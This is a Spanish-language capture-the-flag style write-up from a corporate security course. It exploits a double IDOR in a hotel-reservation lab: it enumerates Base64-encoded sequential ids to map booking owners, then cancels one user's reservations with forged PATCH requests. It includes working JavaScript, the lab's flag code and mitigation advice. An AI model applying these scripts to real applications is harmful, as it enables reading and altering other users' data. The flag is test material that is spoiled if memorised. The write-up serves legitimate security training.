![Origen](https://img.shields.io/badge/Origen-Curso%20Empresa-blueviolet)
![Plataforma](https://img.shields.io/badge/Plataforma-softwareseguro.com.ar-informational)
![Módulo](https://img.shields.io/badge/M%C3%B3dulo-II%20IDOR-blue)
![Objetivo](https://img.shields.io/badge/Objetivo-7%20Lab%20Reservas%20de%20Hotel-green)
![Categoría](https://img.shields.io/badge/Vulnerabilidad-IDOR-critical)

# 🏨 Objetivo 7 — Laboratorio "Reservas de hotel" (IDOR)

> ℹ️ **Nota:** Entrega del **Módulo II** del curso de ciberseguridad pagado por la empresa en la plataforma [softwareseguro.com.ar](https://courses.softwareseguro.com.ar).

---

## 🧠 Enunciado

> Estás autenticada como **lucia** en un sistema de reservas. Objetivo: con la máxima discreción, **anular únicamente las reservas del usuario `esteban`**. Cancelar reservas de **otros** usuarios (que no sean esteban ni tuyas) **invalida** el intento. Podés cancelar tus propias reservas libremente.
>
> **Criterio de éxito:** las reservas de `esteban` quedan canceladas mientras el resto de usuarios conserva las suyas.

---

## 🔍 Análisis

La app ("HotelRes") muestra **solo las reservas de lucia**. Cada fila tiene **Cancelar** y **Reprogramar**. Interceptando las acciones se descubren dos endpoints, ambos vulnerables a **IDOR**:

| Endpoint | Qué hace | Problema |
|---|---|---|
| `GET /reserva/{id}/` | Devuelve el detalle de una reserva en JSON | **IDOR de lectura**: funciona para **cualquier** reserva, no solo las de lucia. Revela el **dueño** (`username`). |
| `PATCH /reserva/{id}/?accion=cancelar` | Cancela una reserva | **IDOR de acción**: cancela **cualquier** reserva por id, sin validar que sea de lucia. |

El `{id}` viaja **codificado en Base64** de un entero secuencial. Ejemplos tomados del DOM:

```
MjA1MzAw  ->  base64 -> 205300   (Garden 363, de lucia)
MjA1MjUy  ->  base64 -> 205252
MjA1MjMw  ->  base64 -> 205230
```

Y el detalle filtra el titular:

```json
GET /reserva/MjA1MzAw/   ->  {"ok": true, "estado": "cancelada", "username": "lucia",
                               "check_in": "2027-02-28", "check_out": "2027-03-03"}
```

---

## 💥 Explotación

La dificultad no es cancelar (el IDOR de acción es directo), sino **cancelar SOLO las de esteban** sin tocar a terceros. Para eso se usa el **IDOR de lectura** para mapear dueños **antes** de cancelar.

### 1) Enumerar el espacio de ids y mapear dueños (read-only)
Los ids válidos van de **204514 a 205326**. Se recorre todo el rango con el `GET` (sin cancelar nada) y se filtra por `username === "esteban"`:

```javascript
async function who(id){
  const r = await fetch(`/reserva/${btoa(String(id))}/`, {credentials:'include'});
  if (r.status !== 200) return null;
  const j = await r.json();
  return { id, u: j.username, e: j.estado };
}
const res = [];
for (let i = 204514; i <= 205326; i++) {           // (en lotes con Promise.all)
  const d = await who(i); if (d) res.push(d);
}
const esteban = res.filter(r => r.u === 'esteban');
const porCancelar = esteban.filter(r => r.e !== 'cancelada').map(r => r.id);
```

Resultado: **esteban tiene 30 reservas** (28 activas + 2 ya canceladas). El resto de los ids pertenecen a otros ~39 usuarios, que **no se tocan**.

### 2) Cancelar SOLO las 28 de esteban (IDOR de acción)

```javascript
function getCookie(n){const m=document.cookie.match('(^|;)\\s*'+n+'\\s*=\\s*([^;]+)');return m?m.pop():'';}
const csrf = getCookie('csrftoken');
for (const id of porCancelar) {
  await fetch(`/reserva/${btoa(String(id))}/?accion=cancelar`, {
    method: 'PATCH',
    headers: { 'X-CSRFToken': csrf },
    credentials: 'include'
  });   // -> 200 para las 28
}
```

### 3) Verificación
Se reconsulta el detalle de las 30 reservas de esteban (todas `cancelada`) y una muestra de otros usuarios (camila, adrián, juan, mónica, diego → **conservan** sus reservas). ✅

---

## ✅ Resultado

| Dato | Valor |
|---|---|
| Reservas de esteban | **30 → todas canceladas** |
| Otros usuarios | **intactos** |
| Mensaje de la app | *"Felicitaciones, pasaste el desafío"* |
| **Código ganador** | `b6a2891ab0256e6a90cb6cddeb0c7e2c` |

Juez: **válido** → laboratorio **Resuelto**. ✅

---

## 🔓 Vulnerabilidad

**IDOR (Insecure Direct Object Reference) doble**, por falta de autorización a nivel de objeto:

- **Lectura:** `GET /reserva/{id}/` entrega el detalle (y el **dueño**) de cualquier reserva sin verificar que pertenezca al usuario de la sesión → fuga de datos + permite mapear a quién pertenece cada id.
- **Acción:** `PATCH /reserva/{id}/?accion=cancelar` cancela cualquier reserva por id sin verificar propiedad → un usuario puede anular reservas ajenas.
- **Agravante:** el id es un **entero secuencial** (solo ofuscado con Base64), 100% **enumerable**. El Base64 **no** es seguridad: es `atob`/`btoa`, reversible por cualquiera.

---

## 🛡️ Mitigación

- **Autorización a nivel de objeto** en el servidor: validar en **cada** endpoint (lectura y acción) que `reserva.username == usuarioDelToken`, salvo roles con permiso explícito. El filtro debe ir **en la consulta** (`WHERE id = :id AND username = :userActual`).
- No confiar en identificadores **predecibles**; el Base64 no aporta seguridad. Usar identificadores no enumerables **además** del control de acceso (defensa en profundidad, nunca como única barrera).
- **Respuestas uniformes** para no distinguir "no existe" de "no es tuyo".
- Registrar/limitar la **enumeración** (rate limiting) de `/reserva/{id}/`.
